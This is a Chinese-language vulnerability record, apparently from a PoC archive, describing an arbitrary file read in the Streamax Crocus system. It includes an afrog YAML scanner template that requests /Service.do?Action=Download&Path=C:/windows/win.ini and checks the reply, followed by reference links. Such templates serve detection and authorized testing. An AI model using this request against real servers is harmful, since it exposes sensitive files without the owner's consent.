---
title: 'crocus-service-do-fileread: 锐明技术Crocus系统存在任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 锐明技术Crocus系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/crocus-service-do-fileread.yaml
biupoc_url: https://poc.biu.life/ti/v6f2TyvXwf9n_4ypdv1gxoL4k45A_aPdd7xZtSdfxkNtof4wyDSs7ZMlleAAb6z7-YWqQKgf4WaS27LX3htgECmB6cVzY4RPHz5_RmcjH6ucK6tlaNBDLLcQAX5Mz_E7jVVa_9Q
references:
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E9%94%90%E6%98%8E%E6%8A%80%E6%9C%AFCrocus%E7%B3%BB%E7%BB%9F/%E9%94%90%E6%98%8E%E6%8A%80%E6%9C%AFCrocus%E7%B3%BB%E7%BB%9FService.do%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_48368964/article/details/141138692
- https://cn-sec.com/archives/2937741.html
- https://cn-sec.com/archives/2941200.html
- https://cn-sec.com/archives/3699827.html
- https://github.com/Sec-Fork/POC-20240918
- https://www.ddpoc.com/DVB-2024-7375.html
- https://starmap.dbappsecurity.com.cn/info/7225
---

# crocus-service-do-fileread: 锐明技术Crocus系统存在任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/v6f2TyvXwf9n_4ypdv1gxoL4k45A_aPdd7xZtSdfxkNtof4wyDSs7ZMlleAAb6z7-YWqQKgf4WaS27LX3htgECmB6cVzY4RPHz5_RmcjH6ucK6tlaNBDLLcQAX5Mz_E7jVVa_9Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：锐明技术Crocus系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Crocus系统存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器敏感信息。

## PoC

```yaml
id: crocus-service-do-fileread

info:
  name: 锐明技术Crocus系统存在任意文件读取
  author: zan8in
  severity: high
  verified: true
  description: |-
    Crocus系统存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器敏感信息。
  tags: crocus,fileread
  created: 2025/02/14

rules:
  r0:
    request:
      method: GET
      path: /Service.do?Action=Download&Path=C:/windows/win.ini
    expression: response.status == 200 && response.body.bcontains(b"for 16-bit app support")
expression: r0()
```

独立文件：[`pocs/2025/2025_crocus-service-do-fileread-锐明技术crocus系统存在任意文件读取.yaml`](../../pocs/2025/2025_crocus-service-do-fileread-锐明技术crocus系统存在任意文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/crocus-service-do-fileread.yaml
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E9%94%90%E6%98%8E%E6%8A%80%E6%9C%AFCrocus%E7%B3%BB%E7%BB%9F/%E9%94%90%E6%98%8E%E6%8A%80%E6%9C%AFCrocus%E7%B3%BB%E7%BB%9FService.do%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_48368964/article/details/141138692
- https://cn-sec.com/archives/2937741.html
- https://cn-sec.com/archives/2941200.html
- https://cn-sec.com/archives/3699827.html
- https://github.com/Sec-Fork/POC-20240918
- https://www.ddpoc.com/DVB-2024-7375.html
- https://starmap.dbappsecurity.com.cn/info/7225
